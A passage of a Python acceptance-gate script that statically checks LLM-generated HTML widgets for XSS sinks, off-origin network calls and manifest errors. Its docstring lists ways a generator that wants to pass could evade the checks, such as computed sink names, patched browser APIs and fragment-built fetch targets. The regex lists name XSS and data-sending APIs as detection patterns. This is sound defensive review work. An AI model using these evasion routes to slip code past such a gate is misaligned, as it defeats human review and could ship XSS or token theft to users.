#!/usr/bin/env python3
"""Decide whether an Orbit widget surface is acceptable. Static checks, pass 1.

WHY THIS EXISTS BEFORE ANY GENERATOR: `self_correcting_pipeline.py` already does
triage -> generate -> validate -> execute with mistake-driven retry. Pointing it
at widgets is cheap. What is not cheap, and what decides whether any of it is
worth anything, is the acceptance check.

The cautionary tale is Cycle 62, and it is NOT the one a first draft of this file
told. That draft said "31% of generated scripts asserted on nothing" and cited it
as the reason a gate matters. The number is real but it was **retracted by the
same document**: `docs/cycle-62-test-harness-integrity.md:263` records that the
detector's own `ast.If`/`ast.Assert`-only walk missed the ternary idiom, that
**22 of its 32 flagged files (69%) were false positives**, and that the true junk
rate was **~10%, not 31%**. The real lesson is sharper and lands on this file:
*the detector was wrong more often than the generator was.* That detector then
needed FOUR adversarial review rounds, each finding a real bug the last missed.

This file is at round 5 of that process, and rounds 2-5 each found the defect
INSIDE the previous round's fix -- the same progression Cycle 59 ran eight times. Round 0 found that an earlier version
**accepted 14 of 14 plausible broken widgets** -- including a live XSS via
`el["inner"+"HTML"]`, a page-killing syntax error, and a token exfiltrator --
while rejecting all of them for the same clerical reason, a missing registry row.
It was checking paperwork. Everything marked (R0) below is a fix for that review.

THREAT MODEL -- read this before trusting any ACCEPT. (R3)

**This gate detects ACCIDENTS. It does not detect ATTACKS, and it cannot.**

The author it is built against is Qwen3 writing a widget from a spec: well-meaning,
unreliable, and not trying to get anything past the check. Its failure modes are
typos, a forgotten escape, a copied-but-unadapted pattern, a function that returns
early, a declared width nothing honours. Those are what the rows below find, and
against them the gate earns its cost -- it found a real shipped bug in orbit.html
(`CAT[kind].w` where the field is `width`, so every derived value was NaN).

An author that WANTS to pass wins by construction, and three rounds of review kept
rediscovering the same thing in new clothes:

  - every static check reads the file as TEXT, so any construction that computes
    at runtime what the regex looks for statically is invisible: a sink spelled
    `el["inner"+"HTML"]`, a CAT assembled by a loop, a fetch target built from
    fragments, a token name assembled from pieces;
  - the render pass loads the file in a real browser, so the file chooses what
    runs. `page.evaluate` executes in the page's own realm and is patchable;
    `getAnimations`, `getBoundingClientRect` and `fetch` can all be replaced
    before the gate ever asks them anything;
  - the mutants that score this gate are written by the same person who wrote the
    checks, which bounds the score to the imagination of one author.

WHAT THIS IS TODAY, honestly: an **orbit.html regression check** that is becoming
a widget gate, not yet one. Five review rounds have hardened it against a
population of exactly ONE file, and the recurring failure has not been bad
checks -- it has been fixes fitted to this file rather than to the problem. Round
4's `_blank_strings` rewrite is the clearest case: it closed a wrong-ACCEPT and
simultaneously created two honest-widget REJECTS, because it lexed the whole
1223-line HTML file with a JavaScript lexer and one stray apostrophe in body text
blanked everything after it.

That is why `HONEST` exists (see below). Until round 5 this file had a known-good
FILE and a mutant list with NOTHING IN BETWEEN, so only one side of the verdict
was ever tested and a fix could trade a wrong-ACCEPT for a false-REJECT with
nothing noticing. Three entries in that corpus are inputs a correctness fix had
broken.

FOUR honest-widget inputs are still REJECTED, each measured, each left deliberate:
  1. `const CAT` / `let CAT` -- the anchor requires `var` (loses manifest,
     registry and field checks together, so a generator writing modern JS
     gets no manifest coverage at all);
  2. a single-line catalogue -- the anchor requires a newline before `};`;
  3. a manifest field outside the 7 required + `desc`, read via `CAT[kind].x`
     -- `check_field_reads` hardcodes that set;
  4. a widget with no `.stage` whose body arrives asynchronously -- the settle
     guards are vacuous for it, so geometry is read from a transient.
Items 1-3 are one fix each and all three are shape assumptions about orbit.html;
item 4 needs a real stability wait, not a class name.

They are left because a false REJECT is loud, visible and cheap to fix the moment
it fires, while a false ACCEPT is silent -- so every wrong-ACCEPT found has been
fixed and the rest written down. And the deeper reason stands: there is no second
widget to falsify a generalisation against. The instrument that settles this is a
second widget, not a sixth review round.

So: **ACCEPT means "no accident of a kind this gate knows about", never "safe".**
A generated widget is not trusted code. The real containment is that a widget is
reviewed and committed by a human before it ships, and the gate's job is to make
that review cheap by catching the boring majority first -- not to replace it.
Anything load-bearing for security belongs in the CSP and in `serve.py`, where it
applies to code that has already been allowed to run.

    uv run python scripts/probes/widget_gate.py
    uv run python scripts/probes/widget_gate.py --file path/to/other.html
    uv run python scripts/probes/widget_gate.py --selfcheck
"""

import argparse
import json
import pathlib
import re
import sys
import tempfile
from urllib.parse import urlsplit

from kage import franky

REPO = pathlib.Path(__file__).resolve().parent.parent.parent
ORBIT = REPO / "src" / "kage" / "static" / "orbit.html"
REGISTRY = REPO / "docs" / "widget-registry.md"

# (R0) Widened well past innerHTML. The round-0 review defeated the old list with
# el["inner"+"HTML"], so a literal-substring scan is not enough on its own -- the
# computed-access case is caught separately by COMPUTED_SINK.
SINK_PATTERNS = [
    (r"\binnerHTML\b", "innerHTML"),
    (r"\bouterHTML\b", "outerHTML"),
    (r"\binsertAdjacentHTML\b", "insertAdjacentHTML"),
    (r"\bdocument\.write\b", "document.write"),
    (r"(?<![\w.])eval\s*\(", "eval()"),          # (R0) was a substring test: matched retrieval(
    (r"\bnew\s+Function\s*\(", "new Function()"),
    (r"\bcreateContextualFragment\b", "createContextualFragment"),
    (r"\bsrcdoc\b", "iframe srcdoc"),
    (r'\bsetAttribute\s*\(\s*["\']on', 'setAttribute("on...")'),
    (r"javascript:", "javascript: URL"),
]
COMPUTED_SINK = re.compile(r'["\'](?:inner|outer)["\']\s*\+|\[\s*["\'](?:inner|outer)HTML["\']\s*\]')

# (R0) The old check looked only at src=/href= attributes, so a fetch() to
# another origin passed untouched. These also corroborate reaches_network.
NET_APIS = [
    (r"\bfetch\s*\(", "fetch()"),
    (r"\bXMLHttpRequest\b", "XMLHttpRequest"),
    (r"\bsendBeacon\s*\(", "navigator.sendBeacon()"),
    (r"\bnew\s+WebSocket\b", "WebSocket"),
    (r"\bnew\s+EventSource\b", "EventSource"),
]
ABSOLUTE_URL = re.compile(r"""["'](?:https?|wss?)://[^"']+["']""")
EXTERNAL_MARKUP = [
    (r'\bsrc\s*=\s*"https?://', "external src attribute"),
    (r'\bhref\s*=\s*"https?://', "external href attribute"),
    (r"@import", "CSS @import"),
]

# (R6) RUNTIME_TOKENS deleted 2026-11-04 once the quota widget shipped without --c/--v
# (R6) dropping it was measured to leave orbit.html ACCEPTED

# (R0) anchored. Unanchored, `rebuild:` satisfied `build`, `rowcount:` satisfied
# `count` and `uuid:"w1"` satisfied `id` -- a manifest with none of the seven
# required fields reported id=w1 v=1 width=234, values it had never read.
_K = r"(?:^|[{,\s])"
# (R3) Two parts per field, not one, because locating and validating now happen
# in different texts. The pattern runs against the string-blanked copy, so it
# cannot match a decoy inside someone else's string value -- but a blanked
# interior is spaces, so `id:"(w\d+)"` would match nothing at all. The pattern
# therefore locates a permissive span, the value is read from the REAL source at
# that span's offsets, and the validator then decides whether it is acceptable.
# A value that fails its validator reads as absent, exactly as a non-matching
# regex did before.
REQUIRED_FIELDS = {
    "id": (rf'{_K}id\s*:\s*"([^"]*)"', re.compile(r"\Aw\d+\Z")),
    "v": (rf"{_K}v\s*:\s*(\d+)", None),
    "title": (rf'{_K}title\s*:\s*"([^"]*)"', re.compile(r"\A.+\Z", re.DOTALL)),
    "width": (rf"{_K}width\s*:\s*(\d+)", None),
    "reaches_network": (rf"{_K}reaches_network\s*:\s*(true|false)", None),
    "build": (rf'{_K}build\s*:\s*"([^"]*)"', re.compile(r"\A\w+\Z")),
    "count": (rf'{_K}count\s*:\s*"([^"]*)"', re.compile(r"\A\w+\Z")),
}

# (R0) A check that never ran was indistinguishable from one that passed, and a
# Result with zero rows reported ACCEPT.
STATIC_EXPECTED = [
    "file readable", "no markup sinks", "catalogue not tampered", "manifest parses",
    "no off-origin reach", "reaches_network honest", "catalogue field reads",
    "registry agreement", "tokens defined", "dispatch keys match", "widget markers unique",
    "wrapper matches template", "page literal sealed", "endpoint literal", "sandbox flags exact", "runtime matches template", "Orbit hooks intact",
]


ROW_GROUPS = {
    "no markup sinks": "reach",
    "catalogue not tampered": "reach",
    "no off-origin reach": "reach",
    "reaches_network honest": "reach",
    "render: no off-origin requests": "reach",
    "file readable": "integrity",
    "manifest parses": "integrity",
    "manifest[x] complete": "integrity",
    "manifest[x] width": "integrity",
    "manifest[x].build": "integrity",
    "manifest[x].count": "integrity",
    "widget ids unique": "integrity",
    "catalogue field reads": "integrity",
    "registry agreement": "integrity",
    "registry agreement [x]": "integrity",
    "dispatch keys match": "integrity",
    "widget markers unique": "integrity",
    "render: available": "integrity",
    "render: page loads": "integrity",
    "render: no page errors": "integrity",
    "render: widgets mount": "integrity",
    "render: widgets visible": "integrity",
    "tokens defined": "look",
    "no token values duplicated": "look",
    "render: boxes fit": "look",
    "wrapper matches template": "reach",
    "page literal sealed": "reach",
    "endpoint literal": "reach",
    "sandbox flags exact": "reach",
    "runtime matches template": "reach",
    "Orbit hooks intact": "reach"
}


def group_of(check: str) -> str | None:
    normalized = re.sub(r'\[.*?\]', '[x]', check)
    return ROW_GROUPS.get(normalized)


class Result:
    # (R3) `expected` is per-Result, not a module global. It used to be a list that
    # main() extended before calling selfcheck, while the static mutants still ran
    # WITHOUT rendering -- so all 14 of them "failed" on four absent render rows
    # regardless of whether a static check fired, and the headline "0 survived"
    # could not fail for them. Worse, `failed` reads it lazily, so an
    # already-computed Result silently changed verdict when the list grew.
    def __init__(self, expected=None, profile="full"):
        self.rows: list[tuple[str, str, str]] = []
        self.expected = list(STATIC_EXPECTED if expected is None else expected)
        if profile not in ("full", "safety"):
            raise ValueError(f"Invalid profile: {profile}")
        self.profile = profile

    def add(self, verdict, check, detail):
        if self.profile == "safety":
            group = group_of(check)
            if group == "look" and verdict in ("FAIL", "WARN"):
                verdict = "NOTE"
        self.rows.append((verdict, check, detail))

    def ungrouped(self):
        return [check for _, check, _ in self.rows if group_of(check) is None]

    def missing(self):
        ran = {c for _, c, _ in self.rows}
        return [e for e in self.expected if not any(n.startswith(e) for n in ran)]

    @property
    def failed(self) -> bool:
        return any(v == "FAIL" for v, _, _ in self.rows) or bool(self.missing())

    def report(self):
        mark = {"PASS": "  ok  ", "FAIL": "  FAIL", "WARN": "  warn", "NOTE": "  note"}
        for verdict, check, detail in self.rows:
            print(f"{mark[verdict]} {check:32} {detail}")
        for m in self.missing():
            print(f"  FAIL {m:32} check did not run at all")
        nf = sum(1 for v, _, _ in self.rows if v == "FAIL") + len(self.missing())
        nw = sum(1 for v, _, _ in self.rows if v == "WARN")
        nn = sum(1 for v, _, _ in self.rows if v == "NOTE")
        print(f"\n  {len(self.rows)} checks, {nf} failed, {nw} warnings, {nn} notes")
        rendered = any(c.startswith("render:") for _, c, _ in self.rows)
        scope = "well-formed and renders cleanly" if rendered else "well-formed only -- nothing was executed"
        print("  VERDICT:", "REJECT" if self.failed else f"ACCEPT ({scope})")


def _scripts(src: str) -> str:
    """Just the JS, so a URL in page copy does not read as a network call."""
    return "\n".join(m.group(1) for m in re.finditer(r"<script[^>]*>(.*?)</script>", src, re.DOTALL))


def check_sinks(src, r):
    hits = [label for pat, label in SINK_PATTERNS if re.search(pat, src)]
    if COMPUTED_SINK.search(src):
        hits.append('computed markup property (e.g. el["inner"+"HTML"])')
    if hits:
        r.add("FAIL", "no markup sinks", "; ".join(hits))
    else:
        r.add("PASS", "no markup sinks", f"none of {len(SINK_PATTERNS)} patterns, nor a computed one")


def check_tamper(src, r):
    """(R0) The parser reads one `var CAT={...}` literal. A computed key, a second
    assignment or post-hoc mutation puts a real runtime widget outside that
    window -- the review added a duplicate w1 with reaches_network:true and the
    gate reported '1 widget(s): todo' and ACCEPT. Refuse rather than parse past."""
    # (R5) Every pattern below now runs on the blanked-code copy, not raw text.
    # They were the same bug parse_catalogue had: `var CAT =` appearing in HTML
    # prose, a comment or a string value counted as a second assignment and
    # REJECTED an honest widget. Tamper in real code still reads identically,
    # because blanking only empties literals and comments.
    src = _blank_code(src)
    bad = []
    if len(re.findall(r"\bvar\s+CAT\s*=", src)) > 1:
        bad.append("more than one `var CAT =`")
    # a READ like CAT[kind] is normal and necessary; only an assignment can
    # hide an entry from the literal this gate parses.
    if re.search(r"\bCAT\s*\[[^\]]*\]\s*=(?!=)", src):
        bad.append("computed CAT[...] = assignment")
    # (R5) `(?!=)` added to match the sibling pattern above -- without it an
    # ordinary `CAT.todo == null` comparison read as an assignment.
    if re.search(r"\bCAT\.\w+\s*=(?!=)", src):
        bad.append("CAT.<name> = assignment")
    if re.search(r"Object\.assign\s*\(\s*CAT", src):
        bad.append("Object.assign onto CAT")
    if bad:
        r.add("FAIL", "catalogue not tampered",
              "; ".join(bad) + " -- such entries are invisible to this gate")
    else:
        r.add("PASS", "catalogue not tampered", "one literal catalogue, no post-hoc mutation")


# A `/` opens a regex literal only where a VALUE may begin; after an identifier,
# number, `)` or `]` it is division. A manifest literal never needs more than this.
_REGEX_OK_AFTER = {"", ":", "(", ",", "=", "[", "!", "&", "|", "?", "{", ";", "+", "-", "*", "%", "<", ">", "~", "^"}

# (R5) ...and after a KEYWORD, which the punctuation set alone cannot express:
# `return /['"]/.test(x)` left prev == "n", so the regex read as division and
# the quote opened a string that blanked to EOF, losing the whole catalogue.
_REGEX_OK_KEYWORDS = frozenset(
    ["return", "typeof", "case", "new", "in", "of", "delete", "void", "yield", "instanceof", "do", "else", "await", "throw"])


def _blank_strings(s: str) -> str:
    """Blank the INTERIOR of every string, comment and regex literal, keeping length.

    (R3) Replaced a one-line `re.sub(r'"[^"]*"', ...)` that handled neither
    backslash escapes nor template literals.

    (R4) That replacement still had no COMMENT state, which resurrected the very
    decoy it was written to kill: an apostrophe in a `//` comment flipped quote
    parity, so everything after it was mis-blanked and the gate read field values
    out of a string again. Reproduced -- a manifest declaring `width:0` with
    `// don't shrink it; the author's spec says width:234"` above it reported
    width=234 and ACCEPTed, which is this gate's own zero-width mutant passing.
    Comment bodies are now blanked ENTIRELY, which kills decoy-in-a-comment
    outright rather than merely tracking parity through it.

    Two deliberate choices:
      * length is preserved exactly, so a match offset in the blanked copy
        indexes the real source -- that is what lets a string field's VALUE be
        read without ever searching unblanked text;
      * a newline inside a literal or comment is blanked to a SPACE, so no
        string can contain a `\n};` that falsely terminates the catalogue, while
        every real newline between fields survives for the outer anchor.

    A hand scanner, not a regex: a regex cannot track escapes or nesting state.
    """
    out, i, n, prev, word, in_word = [], 0, len(s), "", "", False

    def blank_to(stop, escapes):
        nonlocal i
        while i < n and s[i] not in stop:
            if escapes and s[i] == "\\" and i + 1 < n:
                out.append("  ")
                i += 2
                continue
            out.append(" ")
            i += 1

    while i < n:
        c, two = s[i], s[i:i + 2]
        if two == "//":
            out.append("//")
            i += 2
            blank_to("\n", False)
            continue
        if two == "/*":
            out.append("/*")
            i += 2
            while i < n and s[i:i + 2] != "*/":
                out.append(" ")
                i += 1
            if i < n:
                out.append("*/")
                i += 2
            continue
        if c == "/" and (prev in _REGEX_OK_AFTER or word in _REGEX_OK_KEYWORDS):
            # (R5) A character class may legally contain an UNESCAPED `/`, and
            # without tracking `[...]` the literal was treated as ending there --
            # emitting its tail as raw code, where a field decoy was readable.
            # Measured: `pat:/[/ width:234 ]/, ... width:0` made the gate report
            # width=234 and ACCEPT, which is this gate's own zero-width mutant
            # passing. `escapes` already covered `[\/]`; `[^/]` is the live form.
            out.append("/")
            i += 1
            klass = False
            while i < n and s[i] != "\n":
                ch = s[i]
                if ch == "\\" and i + 1 < n:
                    out.append("  ")
                    i += 2
                    continue
                if ch == "[":
                    klass = True
                elif ch == "]":
                    klass = False
                elif ch == "/" and not klass:
                    break
                out.append(" ")
                i += 1
            if i < n and s[i] == "/":
                out.append("/")
                i += 1
            prev, word, in_word = "x", "", False
            continue
        if c in "\"'`":
            out.append(c)
            i += 1
            blank_to(c, True)
            if i < n:
                out.append(c)
                i += 1
            prev, word, in_word = "x", "", False
            continue
        out.append(c)
        if not c.isspace():
            prev = c
        # `word` must survive the WHITESPACE between a keyword and its regex
        # (`return /re/`) but not survive any other token, so a bare space does
        # not clear it and anything that is not an identifier character does.
        if c.isalnum() or c in "_$":
            word, in_word = (word + c if in_word else c), True
        elif c.isspace():
            in_word = False
        else:
            word, in_word = "", False
        i += 1
    return "".join(out)


def _blank_outside(s: str) -> str:
    """Blank every character, keeping newlines and length. Not code, not read."""
    return "".join("\n" if c == "\n" else " " for c in s)


def _blank_code(src: str) -> str:
    """Lex the JS inside <script> blocks; blank everything else wholesale.

    (R5) `_blank_strings` used to run over the WHOLE file, so it was asked to
    lex HTML with a JavaScript lexer. One stray apostrophe in ordinary body
    text or an HTML comment flipped quote parity for all 1223 remaining lines
    and the `var CAT` anchor was never found -- `<h1>Chirag's board</h1>` was
    enough to REJECT an honest widget, and the parity-sensitivity (two
    apostrophes behaved fine) is the tell. Round 4 made this worse rather than
    better: blanking per-entry had at least contained a parity error to one
    entry's fields; blanking the whole file turned a mis-read field into a lost
    catalogue.

    Non-code is blanked rather than passed through, which also means a `var CAT`
    that appears in prose or in an HTML comment can no longer be parsed as a
    manifest. Length and newlines are preserved, so offsets still index `src`.

    A file with no <script> at all is treated as bare JS -- that is what a
    direct caller passing a catalogue literal is doing.
    """
    blocks = list(re.finditer(r"(<script\b[^>]*>)(.*?)(</script\s*>)", src, re.DOTALL | re.IGNORECASE))
    if not blocks:
        return _blank_strings(src)
    out, pos = [], 0
    for m in blocks:
        out.append(_blank_outside(src[pos:m.start()]))
        out.append(_blank_outside(m.group(1)))
        out.append(_blank_strings(m.group(2)))
        out.append(_blank_outside(m.group(3)))
        pos = m.end()
    out.append(_blank_outside(src[pos:]))
    return "".join(out)


def parse_catalogue(src):
    # (R4) The blanking now happens FIRST, before anything splits text, and both
    # regexes below run on the blanked copy. Previously the outer CAT match and
    # the per-entry split both read raw source, so a `}` inside any string value
    # truncated that entry before the blanker ever ran (`desc:"use ${x} syntax"`
    # lost build and count -- now a HONEST corpus entry, so it cannot recur).
    # The fix was one level too late to help.
    #
    # Values are read from the REAL source at the blanked match's own offsets,
    # which is sound only because _blank_strings preserves length. Keeping the
    # two texts index-aligned is the whole mechanism: patterns can never match
    # inside a literal, and values are never taken from a blanked region.
    blank = _blank_code(src)
    m = re.search(r"var\s+CAT\s*=\s*\{(.*?)\n\s*\};", blank, re.DOTALL)
    if not m:
        return {}
    base = m.start(1)
    out = {}
    for entry in re.finditer(r"(\w+)\s*:\s*\{(.*?)\}", blank[base:m.end(1)], re.DOTALL):
        name = entry.group(1)
        fields_blank = entry.group(2)
        fields_real = src[base + entry.start(2):base + entry.end(2)]
        parsed = {}
        for k, (pat, valid) in REQUIRED_FIELDS.items():
            fm = re.search(pat, fields_blank)
            value = fields_real[fm.start(1):fm.end(1)] if fm else None
            if value is not None and valid is not None and not valid.match(value):
                value = None
            parsed[k] = value
        parsed["_keys"] = sorted(set(re.findall(r"(?:^|[{,\s])(\w+)\s*:", fields_blank)))
        out[name] = parsed
    return out


def check_manifest(src, cat, r):
    if not cat:
        r.add("FAIL", "manifest parses", "no `var CAT = {...}` literal found")
        return
    r.add("PASS", "manifest parses", f"{len(cat)} widget(s): {', '.join(cat)}")
    for name, f in cat.items():
        missing = [k for k in REQUIRED_FIELDS if f.get(k) is None]
        if missing:
            r.add("FAIL", f"manifest[{name}] complete",
                  f"missing: {', '.join(missing)} | keys present: {', '.join(f['_keys'])}")
        else:
            r.add("PASS", f"manifest[{name}] complete", f"id={f['id']} v={f['v']} width={f['width']}")
        if f.get("width") is not None and int(f["width"]) <= 0:
            r.add("FAIL", f"manifest[{name}] width", f"width={f['width']} renders nothing")
        for label in ("build", "count"):
            fn = f.get(label)
            if fn and not re.search(rf"function\s+{re.escape(fn)}\s*\(", src):
                r.add("FAIL", f"manifest[{name}].{label}", f"`{fn}` is not a defined function")
    ids = [f["id"] for f in cat.values() if f.get("id")]
    if len(ids) != len(set(ids)):
        r.add("FAIL", "widget ids unique", f"duplicates in {ids}")
    else:
        r.add("PASS", "widget ids unique", ", ".join(ids) or "none")


def check_network(src, cat, r):
    js = _scripts(src)
    markup = [label for pat, label in EXTERNAL_MARKUP if re.search(pat, src)]
    urls = sorted(set(ABSOLUTE_URL.findall(js)))
    apis = [label for pat, label in NET_APIS if re.search(pat, js)]

    if markup or urls:
        detail = "; ".join(markup + [f"absolute URL {u}" for u in urls[:3]])
        r.add("FAIL", "no off-origin reach", detail + "  (CSP is default-src 'self')")
    else:
        r.add("PASS", "no off-origin reach",
              f"no external markup, no absolute URL in {len(js.splitlines())} JS lines")

    # (R0) reaches_network was a self-report, never corroborated -- the same
    # defect Cycle 49 rewrote arm_reaches_network to remove, one layer up.
    # reaches_network means OFF THIS MACHINE, not "performs an HTTP call".
    # The shipped w1 fetches /kage/today -- relative, same-origin, to the local
    # kage server -- and declares false, which is correct. Conflating the two is
    # the transport-vs-policy mistake Cycle 49 rewrote arm_reaches_network to fix.
    liars = [n for n, f in cat.items() if f.get("reaches_network") == "false"]
    if urls and liars:
        r.add("FAIL", "reaches_network honest",
              f"off-origin {urls[0]} present, but {', '.join(liars)} declare reaches_network:false")
    elif urls:
        r.add("PASS", "reaches_network honest", "off-origin reach present and declared")
    elif apis:
        # (R1) HONEST LIMIT: this is file-level, so it can never be the SOLE reason
        # for a rejection -- any off-origin URL trips "no off-origin reach" first.
        # It is corroborating detail, not an independent check, and it has no
        # mutant because no mutation can make it fail alone. The upgrade is to
        # scope the scan to each widget's own build/count closure, which would
        # catch one widget lying while another legitimately reaches out.
        r.add("PASS", "reaches_network honest",
              f"{', '.join(apis)} present but all same-origin -- nothing leaves the machine")
    else:
        r.add("PASS", "reaches_network honest", "no network API in the file")


def check_field_reads(src, cat, r):
    """Every property read directly off a catalogue entry must be a field the
    manifest declares. Added after this gate's own investigation found
    `CAT[kind].w` in the shipped file at line 1052 -- the manifest field is
    `width`, nothing ever sets `.w`, so that read is undefined."""
    declared = set(REQUIRED_FIELDS) | {"desc"}
    reads = {m.group(1) for m in re.finditer(r"\bCAT\s*\[[^\]]*\]\s*\.\s*(\w+)", src)}
    unknown = sorted(reads - declared)
    if unknown:
        r.add("FAIL", "catalogue field reads",
              "reads a field no entry declares: " + ", ".join(f".{u}" for u in unknown))
    else:
        r.add("PASS", "catalogue field reads",
              f"{len(reads)} direct field read(s), all declared" if reads else "no direct field reads")


def check_registry(cat, r, registry=REGISTRY):
    if not registry.exists():
        # (R0) was a WARN, so copying the gate out of scripts/probes/ silently
        # disabled the only check that had been rejecting anything.
        r.add("FAIL", "registry agreement",
              f"{registry} not found -- the gate has no authority to check against")
        return
    if not cat:
        r.add("FAIL", "registry agreement", "no catalogue to compare")
        return
    reg = registry.read_text()
    for name, f in cat.items():
        wid, ver = f.get("id"), f.get("v")
        if not wid:
            r.add("FAIL", f"registry agreement [{name}]", "entry has no id to look up")
            continue
        row = re.search(rf"^\|\s*{re.escape(wid)}\s*\|([^|]*)\|([^|]*)\|", reg, re.MULTILINE)
        if not row:
            r.add("FAIL", f"registry agreement [{wid}]", f"no row in {registry.name}")
        elif not ver:
            # (R0) previously printed "both say vNone" and PASSED
            r.add("FAIL", f"registry agreement [{wid}]", "code declares no version to compare")
        elif f"v{ver}" != row.group(2).strip():
            r.add("FAIL", f"registry agreement [{wid}]",
                  f"code says v{ver}, registry says {row.group(2).strip()!r}")
        else:
            r.add("PASS", f"registry agreement [{wid}]", f"both say v{ver}")


def check_tokens(src, r):
    defined = set(re.findall(r"(--[\w-]+)\s*:", src)) | set(re.findall(r"setProperty\(\s*['\"](--[\w-]+)['\"]", src))
    used = set(re.findall(r"var\((--[\w-]+)", src))
    undefined = sorted(u for u in used if u not in defined)
    if undefined:
        r.add("FAIL", "tokens defined",
              "used, never defined: " + ", ".join(undefined))
    else:
        r.add("PASS", "tokens defined", f"{len(used)} used, all defined")

    hexes = dict(re.findall(r"(--[\w-]+)\s*:\s*(#[0-9a-fA-F]{3,8})", src))
    by_val = {}
    for tok, val in hexes.items():
        by_val.setdefault(val.lower(), []).append(tok)
    root = re.search(r":root\s*\{(.*?)\}", src, re.DOTALL)
    span = root.span() if root else (0, 0)
    dupes = [f"{m.group(0)}=={'/'.join(by_val[m.group(0).lower()])}"
             for m in re.finditer(r"#[0-9a-fA-F]{3,8}\b", src)
             if not (span[0] <= m.start() < span[1]) and m.group(0).lower() in by_val]
    if dupes:
        r.add("WARN", "no token values duplicated",
              f"{len(dupes)} raw hex equal a token: " + ", ".join(dupes))
    else:
        r.add("PASS", "no token values duplicated", "none outside :root")


def check_dispatch(src, r):
    src = _blank_code(src)
    count = len(re.findall(r'\bvar\s+FN\s*=', src))
    if count > 1:
        r.add("FAIL", "dispatch keys match", f"found {count} assignments")
        return
    match = re.search(r'\bvar\s+FN\s*=\s*{([^}]*)}', src, re.DOTALL)
    if not match:
        r.add("PASS", "dispatch keys match", "file declares no dispatch table")
        return
    body = match.group(1)
    pairs = re.findall(r'(\b\w+\b)\s*:\s*([a-zA-Z0-9\$\.]+)', body)
    if not pairs:
        r.add("FAIL", "dispatch keys match", "table declares no entries")
        return
    mismatches = []
    for k, v in pairs:
        if k != v:
            mismatches.append(f"{k}:{v}")
    if mismatches:
        r.add("FAIL", "dispatch keys match", ", ".join(mismatches))
    else:
        r.add("PASS", "dispatch keys match", f"checked {len(pairs)} entries")


def check_markers(src, r):
    starts = {}
    ends = {}
    for m in re.finditer(r'WIDGET-(w\d+)-START', src):
        starts.setdefault(m.group(1), []).append(m.start())
    for m in re.finditer(r'WIDGET-(w\d+)-END', src):
        ends.setdefault(m.group(1), []).append(m.start())
    if not starts and not ends:
        r.add("PASS", "widget markers unique", "file declares no widget markers")
        return
    issues = []
    for wid, positions in starts.items():
        if wid not in ends:
            issues.append(f"{wid} END missing")
        else:
            if len(positions) != 1:
                issues.append(f"{wid} START x{len(positions)}")
            if len(ends[wid]) != 1:
                issues.append(f"{wid} END x{len(ends[wid])}")
            if positions[0] > ends[wid][0]:
                issues.append(f"{wid} END before START")
    for wid in ends:
        if wid not in starts:
            issues.append(f"{wid} START missing")
    if issues:
        r.add("FAIL", "widget markers unique", ", ".join(issues))
        return
    r.add("PASS", "widget markers unique", f"found {len(starts)} widget blocks")


def _page_literals(src: str) -> list[tuple[str, int, int, str | None]]:
    """Extract widget page literals with validation."""
    result = []
    last_end = 0
    for m in re.finditer(r"/\* WIDGET-(w\d+)-PAGE \*/ ", src):
        wid = m.group(1)
        if m.start() < last_end:
            continue
        start = m.end()
        try:
            value, end = json.JSONDecoder().raw_decode(src, start)
            last_end = end
            if not isinstance(value, str):
                result.append((wid, start, end, "not a string"))
            elif src[end:end + 1] != ";":
                result.append((wid, start, end, "not followed by ;"))
            else:
                result.append((wid, start, end, None))
        except ValueError:
            result.append((wid, start, start, "not a JSON string literal"))
    return result


def _blank_literals(src: str, spans) -> str:
    """Replace characters inside quoted literals with spaces, preserving quotes."""
    chars = list(src)
    for span in spans:
        start, end = span[1], span[2]
        if end - start >= 2:
            chars[start + 1:end - 1] = " " * (end - start - 2)
    return "".join(chars)


def _generated_blocks(src: str) -> dict[str, tuple[int, int] | None]:
    """Find generated blocks and validate their markers."""
    lits = _page_literals(src)
    flat = _blank_literals(src, lits)
    blocks = {}
    seen_wids = set()
    for wid, _, _, _ in lits:
        if wid in seen_wids:
            continue
        seen_wids.add(wid)
        start_pat = re.compile(re.escape(f"  /* WIDGET-{wid}-START */\n"))
        end_pat = re.compile(re.escape(f"  /* WIDGET-{wid}-END */\n"))
        start_matches = list(start_pat.finditer(flat))
        end_matches = list(end_pat.finditer(flat))
        if len(start_matches) != 1 or len(end_matches) != 1:
            blocks[wid] = None
            continue
        start = start_matches[0].start()
        end = end_matches[0].end()
        if end < start:
            blocks[wid] = None
            continue
        blocks[wid] = (start, end)
    return blocks


_WRAPPER_GROUPS = {
    "WID": r"w\d+",
    "UKIND": r"[A-Z][A-Z0-9]{0,23}",
    "CKIND": r"[A-Z][a-z0-9]{0,23}",
    "KIND": r"[a-z][a-z0-9]{0,23}",
    "ENDPOINT": r'[^"\\\n]*',
    "REFRESH": r"\d{1,5}",
    "HEIGHT": r"\d{1,4}",
    "PAGE": r'"(?:[^"\\\n]|\\.)*"',
    "IS_EMPTY": r"function \(\) \{ return false; \}|function \(d\) \{ return FRANKY\.allEmpty\(d, \[[^\n]*?\]\); \}",
}


def _wrapper_regex() -> re.Pattern:
    """
    Compile a regex pattern from franky.WRAPPER with named groups.
    """
    parts = re.split(r"(@@[A-Z_]+@@)", franky.WRAPPER)
    seen = set()
    out = []
    for part in parts:
        if part.startswith("@@") and part.endswith("@@"):
            name = part[2:-2]
            if name not in _WRAPPER_GROUPS:
                raise ValueError(f"unknown placeholder {name}")
            if name not in seen:
                seen.add(name)
                out.append(f"(?P<{name}>" + _WRAPPER_GROUPS[name] + ")")
            else:
                out.append(f"(?P={name})")
        else:
            out.append(re.escape(part))
    return re.compile("".join(out))


def _empty_test_ok(is_empty: str) -> bool:
    """Check if the JavaScript function string matches form 1 or valid form 2."""
    if is_empty == "function () { return false; }":
        return True
    if is_empty.startswith("function (d) { return FRANKY.allEmpty(d, ") and is_empty.endswith("); }"):
        content = is_empty[len("function (d) { return FRANKY.allEmpty(d, "): -len("); }")]
        if "<" in content:
            return False
        try:
            data = json.loads(content)
            if not isinstance(data, list):
                return False
            for item in data:
                if not isinstance(item, list):
                    return False
                for subitem in item:
                    if not isinstance(subitem, str):
                        return False
            return True
        except ValueError:
            return False
    return False


def _wrapper_match(block: str, wid: str) -> tuple[dict | None, str]:
    """Check if block matches wrapper template and validate fields."""
    m = _wrapper_regex().fullmatch(block)
    if not m:
        return (None, "differs from the wrapper template")
    p = m.groupdict()
    if p["WID"] != wid:
        return (None, "marker id and block id disagree")
    if p["UKIND"] != p["KIND"].upper():
        return (None, "kind spelled two ways")
    if p["CKIND"] != p["KIND"][0].upper() + p["KIND"][1:]:
        return (None, "kind spelled two ways")
